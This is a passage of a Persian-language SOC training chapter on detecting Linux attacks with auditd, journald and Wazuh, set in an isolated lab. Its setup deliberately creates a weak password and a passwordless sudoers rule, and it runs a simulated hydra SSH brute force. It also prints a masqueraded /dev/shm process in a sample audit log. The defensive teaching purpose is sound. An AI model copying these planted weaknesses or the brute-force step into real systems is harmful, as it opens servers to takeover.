| ‏crontab کاربر | T1053.003 | خیر | ‏`crontab -l -u <user>` و خواندن spool | ‏crontab REPLACE در syslog، auditd |
| ‏/etc/crontab و /etc/cron.d | T1053.003 | بله | ‏cat و مقایسه با بسته | ‏auditd watch، FIM |
| ‏at job | T1053.002 | خیر (اگر at.deny نبندد) | `atq` | ‏auditd |
| ‏SSH authorized_keys | T1098.004 | خیر برای خودش | خواندن فایل‌ها برای همهٔ userها | ‏FIM، auditd watch |
| ‏shell init (`.bashrc`، `/etc/profile.d`) | T1546.004 | برای سیستمی بله | خواندن و مقایسه | ‏FIM، auditd watch |
| `/etc/ld.so.preload` | T1574.006 | بله | فایل باید خالی یا ناموجود باشد | ‏auditd watch |
| ‏rc.local و init.d | T1037.004 | بله | ‏ls و مالکیت بسته | ‏auditd watch |
| ‏udev rule با RUN | T1546.017 | بله | `grep RUN /etc/udev/rules.d/*` | ‏auditd watch |
| ‏PAM module | T1556.003 | بله | ‏.so بدون بسته در پوشهٔ security | ‏auditd watch روی /etc/pam.d |
| ‏kernel module | T1547.006 | بله | ‏`lsmod`، tainted | ‏auditd syscall init_module، finit_module |
| حساب جدید یا UID 0 | T1136.001 | بله | `awk -F: '$3==0' /etc/passwd` | ‏auditd watch، لاگ useradd |
| ‏sudoers | T1548.003 | بله | `/etc/sudoers.d/*` | ‏auditd watch |
| ‏/etc/update-motd.d (Ubuntu) | ‏ID اختصاصی ندارد | بله | ‏ls و مالکیت بسته | ‏auditd، FIM |

دربارهٔ آخری:
در Ubuntu، pam_motd در هر login تعاملی SSH اسکریپت‌های `/etc/update-motd.d/` را با root اجرا می‌کند.
در lab دیدم که حتی hydra هم با هر login موفق این اسکریپت‌ها را اجرا کرد.
من technique اختصاصی برای آن در ATT&CK v20.1 پیدا نکردم.
نزدیک‌ترین گروه Event Triggered Execution (T1546) است.

### 2.13 Techniqueهای این فصل

همهٔ IDها از فایل STIX رسمی ATT&CK v20.1 چک شده‌اند.
‏Defense Evasion در v19 به Stealth (TA0005) و Defense Impairment (TA0112) تقسیم شد.

| Technique | ‏ID | ‏Tactic در v20.1 |
|---|---|---|
| Password Guessing | T1110.001 | Credential Access |
| Remote Services: SSH | T1021.004 | Lateral Movement |
| Valid Accounts: Local Accounts | T1078.003 | ‏Initial Access، Persistence، Privilege Escalation، Stealth |
| Sudo and Sudo Caching | T1548.003 | Privilege Escalation |
| Unix Shell | T1059.004 | Execution |
| Systemd Service | T1543.002 | ‏Persistence، Privilege Escalation |
| Cron | T1053.003 | ‏Execution، Persistence، Privilege Escalation |
| SSH Authorized Keys | T1098.004 | ‏Persistence، Privilege Escalation |
| Match Legitimate Resource Name or Location | T1036.005 | Stealth |
| Masquerade Task or Service | T1036.004 | Stealth |
| Overwrite Process Arguments | T1036.011 | Stealth |
| File Deletion | T1070.004 | Stealth |
| Hidden Files and Directories | T1564.001 | Stealth |
| Linux and Mac File and Directory Permissions Modification | T1222.002 | Defense Impairment |
| Disable or Modify Linux Audit System Log | T1685.004 | Defense Impairment |
| Clear Linux or Mac System Logs | T1685.006 | Defense Impairment |
| Dynamic Linker Hijacking | T1574.006 | ‏Stealth، Execution |
| Compute Hijacking | T1496.001 | Impact |

در منابع قدیمی‌تر این IDها را می‌بینید: T1070.002 (حالا T1685.006)، T1562.012 (حالا T1685.004)، T1562.001 (حالا T1685).
این‌ها در v20.1 revoke شده‌اند.

## 3. SOC in Action

### 3.1 Topology این فصل

‏lab پایه در فصل L1-03 ساخته می‌شود.
اینجا فقط این ماشین‌ها را لازم داریم:

```mermaid
flowchart LR
    subgraph ATT["attacker segment - 10.10.99.0/24 (isolated)"]
        KALI["attacker<br/>10.10.99.5<br/>hydra, ssh, nc"]
    end
    subgraph CORP["corp.internal - 10.10.10.0/24"]
        LNX["SRV-LNX01<br/>10.10.10.30<br/>Ubuntu 24.04, auditd, Wazuh agent"]
        WAZUH["Wazuh manager<br/>10.10.10.50<br/>4.14.x"]
        SO["Security Onion<br/>10.10.10.60<br/>optional in this chapter"]
    end
    KALI -- "SSH 22/tcp" --> LNX
    LNX -- "agent 1514/tcp: journald, audit.log, command, FIM" --> WAZUH
    LNX -. "3333/tcp, scenario only" .-> KALI
    LNX -. "SPAN copy" .-> SO
```

مقادیری که این فصل تعیین می‌کند و فصل‌های بعد هم از آن استفاده می‌کنند:

- ‏**SRV-LNX01** : آدرس 10.10.10.30، hostname برابر `srv-lnx01` (حروف کوچک، روش رایج Linux)، FQDN برابر `srv-lnx01.corp.internal`، timezone برابر UTC.
- ‏**sysadmin** (UID 1000) : حساب admin خود شما، عضو گروه sudo.
- ‏**deploy** (UID 1001) : حساب deployment برنامه، با رمز ضعیف عمدی `Winter2025!` و یک قانون sudo بی‌رمز در `/etc/sudoers.d/90-deploy`.
  این دو اشتباه را در محیط‌های واقعی زیاد می‌بینید و lab آن‌ها را عمداً تکرار می‌کند.

سرور را روی UTC نگه دارید.
در گزارش برای client زمان تهران را هم بنویسید: تهران UTC+03:30 است و DST ندارد.
مثلاً `03:18:42Z` یعنی `06:48:42` به وقت تهران.

مصرف RAM :
‏SRV-LNX01 با 2 GB کافی است.
‏Wazuh manager حدود 4 تا 6 GB و ماشین attacker حدود 2 GB.
‏Security Onion در این فصل اختیاری است و خاموش بماند، مگر برای افزوده 4.
روی سیستم 16 GB راحت جا می‌شود.

ساختن حساب‌های این فصل روی SRV-LNX01 (فقط در lab):

```bash
# SRV-LNX01, root shell (sudo -i as sysadmin)
hostnamectl set-hostname srv-lnx01
timedatectl set-timezone UTC
useradd -m -u 1001 -s /bin/bash deploy
echo 'deploy:Winter2025!' | chpasswd
echo 'deploy ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/90-deploy
chmod 0440 /etc/sudoers.d/90-deploy
visudo -c
```

‏`visudo -c` باید برای هر فایل `parsed OK` بگوید.
یک فایل خراب در sudoers.d می‌تواند sudo را برای همه از کار بیندازد.

### 3.2 مرحله 1 : نقشهٔ لاگ‌های SRV-LNX01

هدف : قبل از هر investigation بدانید روی این سرور چه چیزی ثبت می‌شود و تا کجا عقب می‌رود.

```bash
# SRV-LNX01, root shell
grep -E '^(ID|ID_LIKE|VERSION_ID)=' /etc/os-release
systemctl is-active systemd-journald rsyslog auditd
ls -ld /var/log/journal
journalctl --disk-usage
journalctl --list-boots --no-pager | tail -n 3
ls -la /var/log/auth.log /var/log/syslog /var/log/audit/ 2>&1
```

خروجی نمونه:

```text
ID=ubuntu
ID_LIKE=debian
VERSION_ID="24.04"
active
active
inactive
drwxr-sr-x+ 3 root systemd-journal 4096 Dec  8 09:12 /var/log/journal
Archived and active journals take up 48.0M in the file system.
IDX BOOT ID                          FIRST ENTRY                 LAST ENTRY
 -1 5b0c3e8f6a2d4c71b9e0a4f2d6c8e1a3 Mon 2026-12-08 09:12:44 UTC Tue 2026-12-08 21:40:02 UTC
  0 0f8d2a6c4b1e4f93a7c5d2e8b1f0a6c4 Wed 2026-12-09 07:55:10 UTC Wed 2026-12-09 17:20:31 UTC
-rw-r----- 1 syslog adm 182344 Dec  9 17:20 /var/log/auth.log
-rw-r----- 1 syslog adm 912450 Dec  9 17:20 /var/log/syslog
ls: cannot access '/var/log/audit/': No such file or directory
```

چه می‌فهمیم:

- ‏journald فعال و دائمی است (پوشهٔ `/var/log/journal` وجود دارد) و از 8 دسامبر داده دارد.
- ‏rsyslog فعال است، پس auth.log و syslog هم داریم.
- ‏auditd اصلاً نصب نیست.
  یعنی تا الان هیچ رکوردی از اجرای دستورها نداریم.
  این وضعیت پیش‌فرض Ubuntu است.
- خروجی دقیق `--list-boots` بین نسخه‌های systemd فرق می‌کند. ستون‌ها در systemd 255 همین‌هاست.

روی RHEL 9 همین دستورها معمولاً نشان می‌دهند auditd فعال است، `/var/log/secure` دارید، و `/var/log/journal` وجود ندارد.
برای دائمی کردن journal روی RHEL:

```bash
# RHEL 9, root shell
mkdir -p /var/log/journal
systemd-tmpfiles --create --prefix /var/log/journal
systemctl restart systemd-journald
journalctl --list-boots --no-pager | tail -n 2
```

بعد از reboot باید دو boot ببینید.
این تغییر روی سرور client است، پس قبلش با owner سرور هماهنگ کنید.

### 3.3 مرحله 2 : نصب auditd و ruleهای فصل

‏ruleها در `BASE-02/BASE-02-audit.rules` هستند.
قبل از load، فایل را یک بار کامل بخوانید.
چهار بخش دارد: اجرای ابزارهای خاص (chattr، auditctl)، همهٔ execveها، watch روی جاهای persistence، و syscallهای kernel module.

```bash
# SRV-LNX01, root shell (Ubuntu; on RHEL the package is "audit" and is usually installed)
apt-get install -y auditd
install -m 0640 BASE-02-audit.rules /etc/audit/rules.d/50-base02.rules
augenrules --check
augenrules --load
auditctl -l | grep -c base02
auditctl -s
```

پارامترهای مهم:

- ‏**augenrules --check** : می‌گوید فایل ترکیبی با ruleهای فعلی فرق دارد یا نه.
- ‏**augenrules --load** : فایل‌های rules.d را به ترتیب اسم ترکیب و با `auditctl -R` load می‌کند.
  اسم فایل ما با 50 شروع می‌شود تا بعد از `audit.rules` پیش‌فرض و قبل از `99-finalize.rules` بیاید.
- ‏**auditctl -l** : ruleهای واقعاً loadشده در kernel.
  منبع حقیقت همین است، نه فایل‌ها.
- ‏**auditctl -s** : وضعیت.

خروجی نمونه:

```text
41
enabled 1
failure 1
pid 1288
rate_limit 0
backlog_limit 8192
lost 0
backlog 0
backlog_wait_time 60000
backlog_wait_time_actual 0
loginuid_immutable 0 unlocked
```

- عدد 41 باید با تعداد خطوط `-a` و `-w` فایل برابر باشد.
  اگر کمتر است، یک rule خطا داده و بقیه ممکن است load نشده باشند.
- ‏**enabled 1** : audit روشن است.
  ‏2 یعنی قفل (`-e 2`) و 0 یعنی خاموش.
- ‏**lost 0** : هیچ eventی گم نشده.
  اگر این عدد بالا برود، backlog پر شده و eventها دور ریخته شده‌اند.
  روی سرور شلوغ اولین چیزی است که چک می‌کنید.
- ‏**loginuid_immutable 0 unlocked** : هنوز root می‌تواند loginuid را عوض کند.
  با `--loginuid-immutable` در فایل rules این قفل می‌شود.

**اولین تست** :
با sysadmin از طریق SSH وارد شوید و یک دستور حساس بزنید:

```bash
# SRV-LNX01, sysadmin shell (SSH session)
sudo cat /etc/shadow > /dev/null
```

حالا رکورد را بخوانید:

```bash
# SRV-LNX01, root shell
ausearch -k base02_exec -x /usr/bin/cat -ts recent -i
```

پارامترهای مهم:

- ‏**-k** : فقط eventهای این key.
- ‏**-x** : فقط اجرای این فایل.
- ‏**-ts recent** : ده دقیقهٔ اخیر.
  ‏`today`، `this-hour` و `boot` هم کار می‌کنند.
  اگر تاریخ کامل بدهید، فرمتش به locale بستگی دارد: اول `date '+%x'` را ببینید.
- ‏**-i** : اعداد را به اسم تبدیل می‌کند (uid، syscall، arch).

خروجی (رکوردهای یک event، از پایین به بالا خوانده می‌شود):

```text
----
type=PROCTITLE msg=audit(12/09/26 17:31:05.318:31571) : proctitle=cat /etc/shadow
type=PATH msg=audit(12/09/26 17:31:05.318:31571) : item=1 name=/lib64/ld-linux-x86-64.so.2 inode=42 dev=fe:00 mode=file,755 ouid=root ogid=root rdev=00:00 nametype=NORMAL cap_fp=none cap_fi=none cap_fe=0 cap_fver=0 cap_frootid=0
type=PATH msg=audit(12/09/26 17:31:05.318:31571) : item=0 name=/usr/bin/cat inode=1446 dev=fe:00 mode=file,755 ouid=root ogid=root rdev=00:00 nametype=NORMAL cap_fp=none cap_fi=none cap_fe=0 cap_fver=0 cap_frootid=0
type=CWD msg=audit(12/09/26 17:31:05.318:31571) : cwd=/home/sysadmin
type=EXECVE msg=audit(12/09/26 17:31:05.318:31571) : argc=2 a0=cat a1=/etc/shadow
type=SYSCALL msg=audit(12/09/26 17:31:05.318:31571) : arch=x86_64 syscall=execve success=yes exit=0 a0=0x55d0c1a3e1a8 a1=0x55d0c1a3e1f0 a2=0x55d0c1a3fb10 a3=0x0 items=2 ppid=1703 pid=1704 auid=sysadmin uid=root gid=root euid=root suid=root fsuid=root egid=root sgid=root fsgid=root tty=pts1 ses=3 comm=cat exe=/usr/bin/cat key=base02_exec
```

فیلد به فیلد:

- ‏**msg=audit(12/09/26 17:31:05.318:31571)** : زمان (با `-i` به وقت محلی سیستم، اینجا UTC) و شناسهٔ event، یعنی 31571.
  همهٔ recordهای این event همین شناسه را دارند.
- ‏**syscall=execve success=yes** : یک برنامه با موفقیت اجرا شد.
- ‏**ppid=1703 pid=1704** : ‏PID پدر و خود process.
  پدر یک process دوم sudo است، چون Ubuntu در sudoers گزینهٔ `use_pty` را دارد و sudo دستور را در یک pty جدید اجرا می‌کند.
  به همین دلیل `tty=pts1` است، نه pts0 که session اصلی بود.
- ‏**auid=sysadmin uid=root** : مهم‌ترین جفت این رکورد.
  دستور با root اجرا شد، ولی آدمی که login کرده بود sysadmin است.
- ‏**ses=3** : شمارهٔ session.
  با `ausearch --session 3 -i` همهٔ کارهای این login را می‌بینید.
- ‏**comm و exe** : اسم کوتاه و مسیر واقعی.
- ‏**key=base02_exec** : کدام rule این را گرفت.
- ‏**EXECVE a0 و a1** : argumentها.
  اگر argumentی فاصله یا کاراکتر خاص داشته باشد، در لاگ خام hex نوشته می‌شود و `-i` آن را باز می‌کند.
- ‏**PATH item=0** : خود فایل اجرایی، با inode و owner.
  ‏item=1 همان loader است و برای ما مهم نیست.

روی Ubuntu با AppArmor ممکن است قبل از key یک فیلد `subj=` هم ببینید.
در محیط تست من LSM فعال نبود و این فیلد نیامد.

همان event در لاگ خام (`/var/log/audit/audit.log`)، با فرمت ENRICHED:

```text
type=SYSCALL msg=audit(1796837465.318:31571): arch=c000003e syscall=59 success=yes exit=0 a0=55d0c1a3e1a8 a1=55d0c1a3e1f0 a2=55d0c1a3fb10 a3=0 items=2 ppid=1703 pid=1704 auid=1000 uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 tty=pts1 ses=3 comm="cat" exe="/usr/bin/cat" key="base02_exec"␝ARCH=x86_64 SYSCALL=execve AUID="sysadmin" UID="root" GID="root" EUID="root" SUID="root" FSUID="root" EGID="root" SGID="root" FSGID="root"
type=EXECVE msg=audit(1796837465.318:31571): argc=2 a0="cat" a1="/etc/shadow"
```

‏`␝` را من برای نمایش کاراکتر 0x1d گذاشتم.
در فایل واقعی نامرئی است.
‏`arch=c000003e` یعنی x86_64 و `syscall=59` یعنی execve روی x86_64.

### 3.4 مرحله 3 : رساندن telemetry به Wazuh

‏agent مربوط به Wazuh 4.14 روی Ubuntu 24.04 از قبل journald را می‌خواند.
این را از سورس installer مربوط به agent چک کردم: اگر `journalctl` وجود داشته باشد، یک `<localfile>` با `log_format` برابر journald می‌سازد و فایل‌های auth.log، syslog، kern.log و secure را **اضافه نمی‌کند**.
این رفتار از نسخهٔ 4.9.0 در installer هست.
پس روی SRV-LNX01 لاگ‌های sshd، sudo و cron از journald می‌آیند.
‏audit.log پیش‌فرض خوانده نمی‌شود و باید اضافه شود.

**الف) گروه linux و agent.conf روی manager**

```bash
# Wazuh manager 10.10.10.50, root shell
/var/ossec/bin/agent_groups -a -g linux -q
/var/ossec/bin/manage_agents -l | grep -i srv-lnx01
/var/ossec/bin/agent_groups -a -i 003 -g linux -q
cp BASE-02-wazuh-agent-linux.xml /var/ossec/etc/shared/linux/agent.conf
/var/ossec/bin/verify-agent-conf -f /var/ossec/etc/shared/linux/agent.conf
```

- ‏**manage_agents -l** : شمارهٔ agent مربوط به SRV-LNX01 را پیدا کنید.
  اینجا 003 فرض شده.
- ‏**agent_groups -a -i 003 -g linux** : agent را به گروه اضافه می‌کند.
  ‏`-q` یعنی بدون پرسش تأیید.
- ‏**verify-agent-conf** : خطای XML را قبل از رسیدن به agent نشان می‌دهد.

فایل `BASE-02/BASE-02-wazuh-agent-linux.xml` سه چیز اضافه می‌کند:
خواندن `/var/log/audit/audit.log` با `log_format` برابر audit، اجرای `BASE-02-proc-triage.sh --wazuh` هر 300 ثانیه، و FIM بلادرنگ روی `~/.ssh` همهٔ کاربرها و پوشه‌های persistence.

**ب) آماده کردن agent روی SRV-LNX01**

```bash
# SRV-LNX01, root shell
echo "logcollector.remote_commands=1" >> /var/ossec/etc/local_internal_options.conf
install -m 0750 -o root -g wazuh BASE-02-proc-triage.sh /usr/local/sbin/BASE-02-proc-triage.sh
systemctl restart wazuh-agent
grep -E 'audit.log|base02-proc-triage|journald' /var/ossec/logs/ossec.log | tail -n 5
```

بدون `logcollector.remote_commands=1`، agent دستورهایی را که از agent.conf مرکزی می‌آیند اجرا نمی‌کند.
این یک کنترل امنیتی است: هر کس به manager دسترسی دارد نباید بتواند روی همهٔ agentها دستور اجرا کند.
پس فقط روی hostهایی که لازم است روشنش کنید.

در ossec.log باید خطوطی ببینید که می‌گویند agent در حال monitor کردن `/var/log/audit/audit.log` و command با alias `base02-proc-triage` است.
متن دقیق این خطوط را در این نسخه با چشم خودتان ببینید.

**ج) ruleهای فصل روی manager**

```bash
# Wazuh manager 10.10.10.50, root shell
cp BASE-02-wazuh-rules.xml /var/ossec/etc/rules/
chown wazuh:wazuh /var/ossec/etc/rules/BASE-02-wazuh-rules.xml
chmod 660 /var/ossec/etc/rules/BASE-02-wazuh-rules.xml
/var/ossec/bin/wazuh-analysisd -t && systemctl restart wazuh-manager
```

‏ruleها در بازهٔ 100200 تا 100249 هستند.
‏ruleهای auditd فرزند rule 80700 هستند.
چرا نه ruleهای آماده 80780 تا 80792؟
چون آن‌ها فقط وقتی fire می‌شوند که key در لیست CDB `/var/ossec/etc/lists/audit-keys` باشد، و آن لیست فقط keyهای `audit-wazuh-w`، `audit-wazuh-r`، `audit-wazuh-a`، `audit-wazuh-x` و `audit-wazuh-c` را دارد.
‏keyهای ما در لیست نیستند، پس eventها روی 80700 با level 0 می‌مانند و ruleهای ما آن‌ها را برمی‌دارند.

‏rule 100200 هر execve را با level 3 alert می‌کند تا در lab بتوانید همهٔ اجراها را در dashboard ببینید.
در production آن را 0 کنید.
فرزندانش (100201 تا 100204) همچنان کار می‌کنند.

**د) تست با wazuh-logtest**

```bash
# Wazuh manager 10.10.10.50, root shell
/var/ossec/bin/wazuh-logtest
```

این خط را paste کنید (یک خط sshd، همان شکلی که agent از journald می‌فرستد):

```text
Dec  9 17:40:21 srv-lnx01 sshd[2121]: Failed password for deploy from 10.10.99.5 port 41382 ssh2
```

در Phase 3 باید `id: '5760'` و `description: 'sshd: authentication failed.'` ببینید.
این‌ها را از فایل `0095-sshd_rules.xml` نسخهٔ 4.14.11 خواندم.
من در محیط خودم manager زنده نداشتم و logtest را اجرا نکرده‌ام.
اگر خروجی شما فرق داشت، حرف خروجی شماست و آن را یادداشت کنید.

برای audit هم همین کار را بکنید.
‏logtest یک خط می‌گیرد، پس recordهای یک event را پشت هم در یک خط بگذارید، همان کاری که `log_format` برابر audit روی agent می‌کند:

```text
type=SYSCALL msg=audit(1796872723.684:48262): arch=c000003e syscall=59 success=yes exit=0 a0=560e2bc23d90 a1=560e2bc2ae80 a2=560e2bc29cd0 a3=8 items=2 ppid=1 pid=4235 auid=4294967295 uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 tty=(none) ses=4294967295 comm="kswapd0" exe="/dev/shm/kswapd0" key="base02_exec" type=EXECVE msg=audit(1796872723.684:48262): argc=1 a0="[kworker/1:2]" type=CWD msg=audit(1796872723.684:48262): cwd="/" type=PATH msg=audit(1796872723.684:48262): item=0 name="/dev/shm/kswapd0" inode=10 dev=00:1c mode=0100755 ouid=0 ogid=0 rdev=00:00 nametype=NORMAL
```

انتظار: زنجیرهٔ 80700، 100200، 100201، 100203 و در آخر 100204 با level 12.
‏Wazuh فقط rule آخر زنجیره را alert می‌کند.

### 3.5 مرحله 4 : SSH brute force و خواندن آن در auth.log و journal

**شبیه‌سازی**

اسکریپت `BASE-02/BASE-02-ssh-bruteforce-sim.sh` روی ماشین attacker اجرا می‌شود.
اول با چهار اسم کاربری که روی سرور وجود ندارند امتحان می‌کند، بعد یک wordlist هفده‌تایی را روی deploy می‌زند که آخرین رمزش رمز lab است.
اسکریپت فقط هدف‌های داخل 10.10.10.0/24 را قبول می‌کند.

```bash
# attacker 10.10.99.5, normal user shell
bash BASE-02-ssh-bruteforce-sim.sh --target 10.10.10.30
```

خروجی آخر hydra:

```text
[22][ssh] host: 10.10.10.30   login: deploy   password: Winter2025!
1 of 1 target successfully completed, 1 valid password found
```

**خواندن در auth.log**

```bash
# SRV-LNX01, root shell
grep -E 'sshd\[[0-9]+\]' /var/log/auth.log | grep -F '10.10.99.5' | head -n 12
```

خروجی (بخشی از اجرای واقعی، با IP و host مربوط به lab):

```text
2026-12-09T17:40:03.368526+00:00 srv-lnx01 sshd[2104]: Invalid user admin from 10.10.99.5 port 59400
2026-12-09T17:40:03.638064+00:00 srv-lnx01 sshd[2106]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.10.99.5
2026-12-09T17:40:06.013042+00:00 srv-lnx01 sshd[2106]: Failed password for invalid user admin from 10.10.99.5 port 59404 ssh2
2026-12-09T17:40:11.096704+00:00 srv-lnx01 sshd[2106]: PAM 1 more authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.10.99.5
2026-12-09T17:40:39.383657+00:00 srv-lnx01 sshd[2163]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.10.99.5  user=deploy
2026-12-09T17:40:41.171613+00:00 srv-lnx01 sshd[2163]: Failed password for deploy from 10.10.99.5 port 41382 ssh2
2026-12-09T17:40:44.775503+00:00 srv-lnx01 sshd[2163]: Failed password for deploy from 10.10.99.5 port 41382 ssh2
2026-12-09T17:40:45.763687+00:00 srv-lnx01 sshd[2165]: Connection closed by authenticating user deploy 10.10.99.5 port 41408 [preauth]
2026-12-09T17:40:45.800844+00:00 srv-lnx01 sshd[2162]: Accepted password for deploy from 10.10.99.5 port 41380 ssh2
2026-12-09T17:40:45.801990+00:00 srv-lnx01 sshd[2162]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(uid=0)
2026-12-09T17:40:45.819259+00:00 srv-lnx01 sshd[2162]: pam_unix(sshd:session): session closed for user deploy
```

خط به خط:

- ‏**Invalid user admin** : کاربر admin روی سرور وجود ندارد.
  ‏sshd این را قبل از بررسی رمز ثبت می‌کند.
  ‏Wazuh rule 5710.
- ‏**pam_unix... authentication failure... rhost=** : همان تلاش از دید PAM.
  برای کاربر ناموجود فیلد `user=` ندارد، برای deploy دارد.
  این خط‌ها تکرار همان failure هستند. آن‌ها را جدا نشمارید.
- ‏**Failed password for invalid user admin** : رمز اشتباه برای کاربر ناموجود.
  ‏Wazuh این را هم 5710 می‌گیرد، چون rule 5710 در ruleset قبل از 5716 روی متن `invalid user` match می‌کند.
- ‏**PAM 1 more authentication failure** : خلاصه‌ای که PAM موقع بستن اتصال می‌دهد.
- ‏**Failed password for deploy** : کاربر وجود دارد و رمز اشتباه است.
  ‏Wazuh rule 5760، و بعد از 8 بار از یک IP در 120 ثانیه rule 5763 با level 10.
- ‏**sshd[2163]** : PID مربوط به process که این اتصال را جلو می‌برد.
  هر اتصال PID خودش را دارد و چند تلاش داخل یک اتصال PID مشترک دارند.
  ‏hydra با `-t 4` چهار اتصال موازی دارد.
- ‏**port 41382** : پورت مبدأ attacker. برای تطبیق با PCAP و Zeek در Security Onion به کار می‌آید.
- ‏**ssh2** : نسخهٔ پروتکل. همیشه همین است.
- ‏**Connection closed by authenticating user deploy... [preauth]** : اتصالی که قبل از تمام شدن احراز هویت بسته شد.
  ‏hydra بعد از پیدا کردن رمز بقیهٔ اتصال‌ها را می‌بندد.
- ‏**Accepted password for deploy** : موفقیت.
  ‏`password` یعنی روش احراز هویت. برای کلید `publickey` می‌آید.
  ‏Wazuh rule 5715 و چون چند ثانیه بعد از 5763 از همان IP است، rule 40112 با level 12.
- ‏**session opened... session closed** در همان ثانیه : login خودکار ابزار.
  ‏hydra فقط رمز را تست کرد و بیرون رفت.
  انسان معمولاً چند دقیقه می‌ماند.

**همان چیز در journal**

```bash
# SRV-LNX01, root shell (Ubuntu unit name is ssh; on RHEL use -u sshd)
journalctl -u ssh --since "2026-12-09 17:40:00 UTC" --until "2026-12-09 17:41:00 UTC" --no-pager | grep -E 'Accepted|Failed password for deploy' | tail -n 3
```

```text
Dec 09 17:40:41 srv-lnx01 sshd[2163]: Failed password for deploy from 10.10.99.5 port 41382 ssh2
Dec 09 17:40:44 srv-lnx01 sshd[2163]: Failed password for deploy from 10.10.99.5 port 41382 ssh2
Dec 09 17:40:45 srv-lnx01 sshd[2162]: Accepted password for deploy from 10.10.99.5 port 41380 ssh2
```

فرمت پیش‌فرض journalctl همان فرمت قدیمی syslog است، بدون سال و بدون timezone.
برای گزارش `--utc` یا `-o short-iso` بزنید.

برای اثبات اینکه خط Accepted واقعاً از sshd آمده، نه از `logger`:

```bash
# SRV-LNX01, root shell
journalctl -u ssh --since "2026-12-09 17:40:45 UTC" --until "2026-12-09 17:40:46 UTC" -o verbose --no-pager | grep -E '^ +(MESSAGE|_COMM|_EXE|_PID|_SYSTEMD_UNIT|SYSLOG_IDENTIFIER|_TRANSPORT)='
```

```text
    SYSLOG_IDENTIFIER=sshd
    _TRANSPORT=syslog
    _PID=2162
    _COMM=sshd
    _EXE=/usr/sbin/sshd
    _SYSTEMD_UNIT=ssh.service
    MESSAGE=Accepted password for deploy from 10.10.99.5 port 41380 ssh2
```

- ‏**_COMM و _EXE** : همان process واقعی sshd.
  اگر یک user با logger این خط را ساخته بود، این‌جا `logger` و `/usr/bin/logger` می‌دیدید.
- ‏**_SYSTEMD_UNIT=ssh.service** : در Ubuntu اسم unit همین است، حتی با socket activation.
- ‏**_TRANSPORT=syslog** : sshd از API مربوط به syslog استفاده می‌کند.

ترتیب این fieldها در خروجی verbose به ترتیب ذخیره‌شان است، نه این ترتیب.

**شمردن و خلاصه کردن**

تلاش‌های ناموفق به تفکیک IP و کاربر:

```bash
# SRV-LNX01, root shell
journalctl -t sshd -t sshd-session --since "2026-12-09 17:00 UTC" -o cat --no-pager \
  | grep -oE 'Failed password for (invalid user )?[^ ]+ from [0-9.]+' \
  | awk '{print $NF, ($4=="invalid" ? "invalid:"$6 : $4)}' | sort | uniq -c | sort -rn
```

```text
     16 10.10.99.5 deploy
      3 10.10.99.5 invalid:admin
      3 10.10.99.5 invalid:oracle
      3 10.10.99.5 invalid:test
      3 10.10.99.5 invalid:ubuntu1
```

- ‏**-o cat** : فقط MESSAGE را چاپ می‌کند، بدون زمان و host.
- ‏**-t sshd -t sshd-session** : روی OpenSSH 9.8 به بعد بدون دومی بخشی از پیام‌ها را از دست می‌دهید.
  روی Ubuntu 24.04 دومی چیزی برنمی‌گرداند و ضرری هم ندارد.

موفقیت‌ها از همان IP:

```bash
# SRV-LNX01, root shell
journalctl -t sshd -t sshd-session --since "2026-12-09 17:00 UTC" -o short-iso --no-pager | grep -E 'Accepted [a-z-]+ for .* from 10\.10\.99\.5'
```

اگر IPی هم failureهای زیاد دارد و هم Accepted، یعنی رمزی پیدا شده.
این مهم‌ترین سؤال triage است.

‏**lastb و last**

```bash
# SRV-LNX01, root shell
lastb -i | head -n 5
last -i | head -n 5
```

```text
deploy   ssh:notty    10.10.99.5       Wed Dec  9 17:40 - 17:40  (00:00)
deploy   ssh:notty    10.10.99.5       Wed Dec  9 17:40 - 17:40  (00:00)
ubuntu1  ssh:notty    10.10.99.5       Wed Dec  9 17:40 - 17:40  (00:00)
ubuntu1  ssh:notty    10.10.99.5       Wed Dec  9 17:40 - 17:40  (00:00)
test     ssh:notty    10.10.99.5       Wed Dec  9 17:40 - 17:40  (00:00)
```

‏lastb تلاش‌های ناموفق را از `/var/log/btmp` نشان می‌دهد، حتی برای کاربرهای ناموجود.
‏`ssh:notty` یعنی بدون terminal.

نکتهٔ مهم: در lab، `last` برای loginهای hydra و برای `ssh deploy@host 'command'` هیچ خطی نشان نداد.
‏wtmp فقط sessionهایی را ثبت می‌کند که terminal گرفته‌اند.
پس `last` خالی یعنی «login تعاملی ثبت نشده»، نه «کسی login نکرده».
منبع کامل loginها sshd در journal یا auth.log است.

**در Wazuh**

در dashboard، در Discover روی index pattern مربوط به `wazuh-alerts-*`:

```text
agent.name:"srv-lnx01" and rule.id:(5710 or 5712 or 5760 or 5763 or 5715 or 40112 or 100220)
```

انتظار شما بر اساس ruleset:

| ‏rule.id | ‏level | چه زمانی |
|---|---|---|
| 5710 | 5 | هر Invalid user و هر Failed password for invalid user |
| 5712 | 10 | هشت بار 5710 از یک IP در 120 ثانیه |
| 5760 | 5 | هر Failed password برای کاربر موجود |
| 5763 | 10 | هشت بار 5760 از یک IP در 120 ثانیه |
| 5715 | 3 | ‏Accepted |
| 40112 | 12 | ‏Accepted از IPی که تا 240 ثانیه قبل alert گروه authentication_failures داشته |
| 100220 | 12 | همان، تا 3600 ثانیه (rule این فصل). اگر 40112 match کند، 40112 برنده است |

‏rule 5712 و 5763 با `ignore="60"` بعد از هر fire تا 60 ثانیه دوباره fire نمی‌شوند.
پس تعداد alertها عدد تلاش‌ها نیست.
برای شمردن، همان 5710 و 5760 را بشمارید.

### 3.6 مرحله 5 : ساختن و پیدا کردن persistence آزمایشی

هدف : یک service و دو cron بی‌خطر بسازید، ببینید auditd چه ثبت می‌کند، و بعد مثل یک hunter آن‌ها را پیدا کنید.

**ساختن (با sysadmin و sudo)**

```bash
# SRV-LNX01, sysadmin shell, then: sudo -i
cat > /etc/systemd/system/base02-demo.service <<'EOF'
[Unit]
Description=BASE-02 demo service (harmless)

[Service]
ExecStart=/usr/bin/sleep infinity

[Install]
WantedBy=multi-user.target
EOF
systemctl daemon-reload
systemctl enable --now base02-demo.service
